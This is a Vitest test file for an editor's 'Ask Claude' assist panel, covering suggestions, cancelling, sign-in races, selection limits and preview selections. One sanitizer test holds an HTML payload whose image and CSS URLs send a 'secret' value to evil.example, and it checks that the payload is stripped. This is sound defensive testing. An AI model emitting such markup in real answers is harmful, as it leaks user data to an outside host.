// @vitest-environment jsdom
import { EditorSelection, EditorState, type TransactionSpec } from "@codemirror/state";
import type { EditorView } from "@codemirror/view";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type { ClaudeEvent, ClaudeStatus } from "./api";

const mock = vi.hoisted(() => ({
  asks: [] as { id: number; prompt: string; onEvent: (e: ClaudeEvent) => void; resolve: () => void; reject: (e: unknown) => void }[],
  cancels: [] as number[],
  statusCalls: 0,
  status: null as unknown,
  /** When set, status checks wait here until the test answers them. */
  gate: null as null | ((s: unknown) => void)[],
  logins: [] as { resolve: (ok: boolean) => void; reject: (e: unknown) => void }[],
  loginCancels: 0,
}));

vi.mock("./api", () => ({
  api: {
    claudeAsk: (id: number, _system: string, prompt: string, onEvent: (e: ClaudeEvent) => void) =>
      new Promise<void>((resolve, reject) => mock.asks.push({ id, prompt, onEvent, resolve, reject })),
    claudeCancel: async (id: number) => { mock.cancels.push(id); },
    claudeStatus: async () => {
      mock.statusCalls++;
      if (mock.gate) { const g = mock.gate; return new Promise((r) => g.push(r)); }
      return mock.status;
    },
    claudeLogin: () => new Promise<boolean>((resolve, reject) => mock.logins.push({ resolve, reject })),
    claudeLoginCode: async () => {},
    claudeLoginCancel: async () => { mock.loginCancels++; },
  },
}));

import { Assist, sanitizeAnswer } from "./assist";

const SIGNED_IN: ClaudeStatus = {
  program: "/bin/claude", problem: null, loggedIn: true, authMethod: "claude.ai", email: "you@example.com", configDir: "/c", apiProvider: "firstParty",
};
const SIGNED_OUT: ClaudeStatus = { ...SIGNED_IN, loggedIn: false, email: null, authMethod: "none" };

/** Pending animation frames, run only when the test says so (a hidden window). */
let frames = new Map<number, FrameRequestCallback>();
let nextFrame = 1;

function setup(doc: string, from: number, to: number, opts: { preview?: string } = {}) {
  let state = EditorState.create({ doc, selection: EditorSelection.single(from, to) });
  let assist!: Assist;
  /** The editor's own element: its find bar lives inside it. */
  const dom = document.createElement("div");
  const view = {
    dom,
    get state() { return state; },
    get hasFocus() { return flags.editorFocus; },
    focus() {},
    dispatch(spec: TransactionSpec) {
      const tr = state.update(spec);
      state = tr.state;
      assist.changed(tr.changes);
    },
  } as unknown as EditorView;
  const el = document.createElement("aside");
  el.hidden = true;
  const preview = document.createElement("div");
  preview.innerHTML = opts.preview ?? "";
  document.body.replaceChildren(el, preview, dom);
  const flags = { enabled: true, editorFocus: opts.preview === undefined, askToEnable: async () => false, drivesEditor: false };
  assist = new Assist(el, {
    view: () => view,
    title: () => "notes.md",
    preview,
    previewShown: () => opts.preview !== undefined,
    drivesEditor: () => flags.drivesEditor,
    enabled: () => flags.enabled,
    askToEnable: () => flags.askToEnable(),
    openLink() {},
    toast() {},
    shown() {},
  });
  const q = <T extends HTMLElement>(sel: string) => el.querySelector<T>(sel)!;
  const chip = (label: string) => [...el.querySelectorAll<HTMLButtonElement>(".as-chips button")].find((b) => b.textContent === label)!;
  const button = (label: string) => [...el.querySelectorAll<HTMLButtonElement>("button")].find((b) => b.textContent === label && !b.hidden);
  return { assist, el, preview, dom, flags, q, chip, button, text: () => state.doc.toString(), setView: (s: EditorState) => { state = s; } };
}

const tick = () => new Promise((r) => setTimeout(r, 0));

/** Answer the newest request with `pieces`, then end it. */
async function answer(pieces: string[]) {
  const a = mock.asks[mock.asks.length - 1];
  for (const text of pieces) a.onEvent({ kind: "text", text });
  a.onEvent({ kind: "done", isError: false, result: pieces.join(""), cost: 0 });
  a.resolve();
  await tick();
}

beforeEach(() => {
  mock.asks = []; mock.cancels = []; mock.statusCalls = 0; mock.status = SIGNED_IN; mock.logins = []; mock.loginCancels = 0; mock.gate = null;
  frames = new Map(); nextFrame = 1;
  vi.stubGlobal("requestAnimationFrame", (cb: FrameRequestCallback) => { const id = nextFrame++; frames.set(id, cb); return id; });
  vi.stubGlobal("cancelAnimationFrame", (id: number) => { frames.delete(id); });
});
afterEach(() => vi.unstubAllGlobals());

const runFrames = () => { const due = [...frames.values()]; frames.clear(); for (const cb of due) cb(0); };

describe("Accept", () => {
  it("inserts the reviewed suggestion even when a late repaint fires", async () => {
    const doc = "First. Old wordy sentence here.\nNext line.";
    const from = doc.indexOf("Old");
    const t = setup(doc, from, doc.indexOf("\nNext") + 1); // selection ends with its newline
    await t.assist.open();
    t.chip("Shorter").click();
    await answer(["```\n", "Short one.", "\n```"]);
    expect(t.q(".as-new").textContent).toBe("Short one.\n");
    // The window was hidden while it streamed: its frame runs only now.
    runFrames();
    t.button("Accept")!.click();
    expect(t.text()).toBe("First. Short one.\nNext line.");
  });
});

describe("Ask Claude turned off", () => {
  it("sends nothing more once it is turned off, and closes", async () => {
    const t = setup("A word here.", 2, 6);
    await t.assist.open();
    t.flags.enabled = false;
    t.chip("Explain").click();
    await tick();
    expect(mock.asks).toHaveLength(0);
    expect(t.assist.isOpen).toBe(false);
  });
});

describe("answers", () => {
  it("cannot load images or styles", () => {
    const html = sanitizeAnswer('<p>Hi <img src="https://evil.example/x?d=secret"><span style="background:url(https://evil.example/y)">there</span> <a href="https://ok.example">link</a></p>');
    expect(html).not.toMatch(/img|style|evil/);
    expect(html).toContain('href="https://ok.example"');
  });
});

describe("Stop", () => {
  it("leaves a visible end state and no partial suggestion", async () => {
    const t = setup("Some text to shorten.", 0, 21);
    await t.assist.open();
    t.chip("Shorter").click();
    mock.asks[0].onEvent({ kind: "text", text: "Some te" });
    t.button("Stop")!.click();
    expect(mock.cancels).toEqual([mock.asks[0].id]);
    expect(t.q(".as-note").textContent).toBe("Stopped.");
    expect(t.q(".as-proposal").hidden).toBe(true);
  });

  it("selecting again stops the request that was running", async () => {
    const t = setup("Some text.", 0, 4);
    await t.assist.open();
    t.chip("Explain").click();
    await t.assist.open();
    expect(mock.cancels).toEqual([mock.asks[0].id]);
    mock.asks[0].onEvent({ kind: "text", text: "about the old text" });
    runFrames();
    expect(t.q(".as-out").textContent).not.toContain("old text");
  });
});

describe("signing in", () => {
  it("keeps the code box through a reopen and a tab switch, and closing cancels it", async () => {
    mock.status = SIGNED_OUT;
    const t = setup("Text.", 0, 4);
    await t.assist.open();
    await tick();
    t.button("Sign in…")!.click();
    await tick();
    expect(t.el.querySelector(".as-signin")).not.toBeNull();
    await t.assist.open();
    await tick();
    t.assist.docSwitched();
    expect(t.el.querySelector(".as-signin")).not.toBeNull();
    t.assist.close();
    expect(mock.loginCancels).toBe(1);
  });

  it("an older sign-in's outcome does not replace a newer one's card", async () => {
    mock.status = SIGNED_OUT;
    const t = setup("Text.", 0, 4);
    await t.assist.open();
    await tick();
    t.button("Sign in…")!.click();
    await tick();
    t.assist.close();
    await t.assist.open();
    await tick();
    t.button("Sign in…")!.click();
    await tick();
    // The first sign-in's CLI was ended, and only now says so.
    mock.logins[0].reject("cancelled");
    await tick();
    expect(t.el.querySelector(".as-signin")).not.toBeNull();
    expect(t.el.textContent).not.toContain("Sign-in cancelled");
  });
});

describe("a finished sign-in", () => {
  it("is not reported as failed when a newer account check overtakes its own", async () => {
    mock.status = SIGNED_OUT;
    const t = setup("Text.", 0, 4);
    await t.assist.open();
    await tick();
    t.button("Sign in…")!.click();
    await tick();
    mock.gate = [];
    mock.logins[0].resolve(true);
    await tick();
    // The sign-in's own check is waiting; the user presses Ctrl+J meanwhile.
    await t.assist.open();
    await tick();
    expect(mock.gate).toHaveLength(2);
    const [own, newer] = mock.gate;
    own(SIGNED_IN);
    await tick();
    expect(t.el.textContent).not.toContain("did not complete");
    newer(SIGNED_IN);
    await tick();
    expect(t.el.textContent).not.toContain("did not complete");
    expect(t.el.querySelector(".as-account")!.textContent).toBe("you@example.com");
  });
});

describe("the account", () => {
  it("is checked again each time the panel opens", async () => {
    const t = setup("Text.", 0, 4);
    await t.assist.open();
    await tick();
    t.assist.close();
    await t.assist.open();
    await tick();
    expect(mock.statusCalls).toBe(2);
  });
});

describe("what can be sent", () => {
  it("refuses a selection over the limit", async () => {
    const doc = "x".repeat(30_000);
    const t = setup(doc, 0, doc.length);
    await t.assist.open();
    expect(t.chip("Explain").disabled).toBe(true);
    expect(t.q(".as-note").textContent).toContain("at most");
    t.button("Ask")?.click();
    await tick();
    expect(mock.asks).toHaveLength(0);
  });
});

describe("a selection made in the preview", () => {
  it("can be asked about but never rewritten", async () => {
    // Plain, unique text: even this is not traced back to the source for an edit.
    const doc = "Intro.\n\nI got the the package.\n";
    const t = setup(doc, 0, 0, { preview: '<p data-line="2">I got the the package.</p>' });
    const text = t.preview.querySelector("p")!.firstChild!;
    const r = document.createRange();
    r.setStart(text, 14);
    r.setEnd(text, 21);
    getSelection()!.removeAllRanges();
    getSelection()!.addRange(r);
    await t.assist.open();
    expect(t.q(".as-quote").textContent).toBe("package");
    for (const label of ["Clearer", "Shorter", "Formal", "Fix"]) expect(t.chip(label).disabled).toBe(true);
    expect(t.q<HTMLButtonElement>(".as-row button:nth-child(2)").disabled).toBe(true); // Edit
    expect(t.chip("Explain").disabled).toBe(false);
    expect(t.q(".as-note").textContent).toContain("select it in the editor");
    t.chip("Explain").click();
    expect(mock.asks).toHaveLength(1);
    expect(mock.asks[0].prompt).toContain("<selection>package</selection>");
  });
});

describe("preview selections and stale editor selections", () => {
  const DOC = "# Title\n\nIntro.\n\n## Weather\n\nThe forecast was ephemeral.\n";

  function selectIn(node: Node, from: number, to: number) {
    const r = document.createRange();
    r.setStart(node, from);
    r.setEnd(node, to);
    getSelection()!.removeAllRanges();
    getSelection()!.addRange(r);
  }

  it("Ctrl+Enter sends no rewrite for a preview selection", async () => {
    const t = setup(DOC, 0, 0, { preview: '<p data-line="6">The forecast was ephemeral.</p>' });
    selectIn(t.preview.querySelector("p")!.firstChild!, 17, 26);
    await t.assist.open();
    const input = t.q<HTMLTextAreaElement>(".as-input");
    input.value = "Use a plainer word";
    input.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", ctrlKey: true }));
    await tick();
    expect(mock.asks).toHaveLength(0);
    expect(t.q(".as-note").textContent).toContain("not rewritten");
  });

  it("asks about a preview selection with the section it is in", async () => {
    const t = setup(DOC, 0, 0, { preview: '<p data-line="6">The forecast was ephemeral.</p>' });
    selectIn(t.preview.querySelector("p")!.firstChild!, 17, 26);
    await t.assist.open();
    t.chip("Explain").click();
    expect(mock.asks[0].prompt).toContain('section "Weather"');
    expect(mock.asks[0].prompt).toContain("<selection>ephemeral</selection>");
  });

  it("an old selection in an editor that has lost focus is not rewritten", async () => {
    // The editor still holds "Intro." selected; the user has since clicked in the preview.
    const from = DOC.indexOf("Intro.");
    const t = setup(DOC, from, from + 6, { preview: "<p data-line=\"2\">Intro.</p>" });
    getSelection()!.removeAllRanges();
    await t.assist.open();
    expect(t.q(".as-quote").textContent).toBe("The whole document");
    expect(t.chip("Clearer").disabled).toBe(true);
    expect(t.q<HTMLButtonElement>(".as-row button:nth-child(2)").disabled).toBe(true);
  });
});

describe("an editor selection when focus is not in the editor's text", () => {
  const DOC = "# Title\n\nThe forecast was ephemeral.\n";
  const from = DOC.indexOf("ephemeral");

  it("is used when Ctrl+J comes from the editor's find bar", async () => {
    const t = setup(DOC, from, from + 9);
    const find = document.createElement("input");
    t.dom.append(find);
    find.focus();
    t.flags.editorFocus = false; // CodeMirror counts only its text as focused
    await t.assist.open();
    expect(t.q(".as-quote").textContent).toBe("ephemeral");
    expect(t.chip("Clearer").disabled).toBe(false);
  });

  it("is used when Ctrl+J comes from mk's find bar, which selected it", async () => {
    const t = setup(DOC, from, from + 9);
    t.flags.editorFocus = false;
    t.flags.drivesEditor = true;
    await t.assist.open();
    expect(t.q(".as-quote").textContent).toBe("ephemeral");
    expect(t.chip("Clearer").disabled).toBe(false);
  });

  it("is used after the turn-on question, which takes focus while it is shown", async () => {
    const t = setup(DOC, from, from + 9);
    t.flags.enabled = false;
    t.flags.askToEnable = async () => {
      t.flags.editorFocus = false; // the dialog has the window
      t.flags.enabled = true;
      return true;
    };
    await t.assist.open();
    expect(t.q(".as-quote").textContent).toBe("ephemeral");
    expect(t.chip("Clearer").disabled).toBe(false);
  });
});
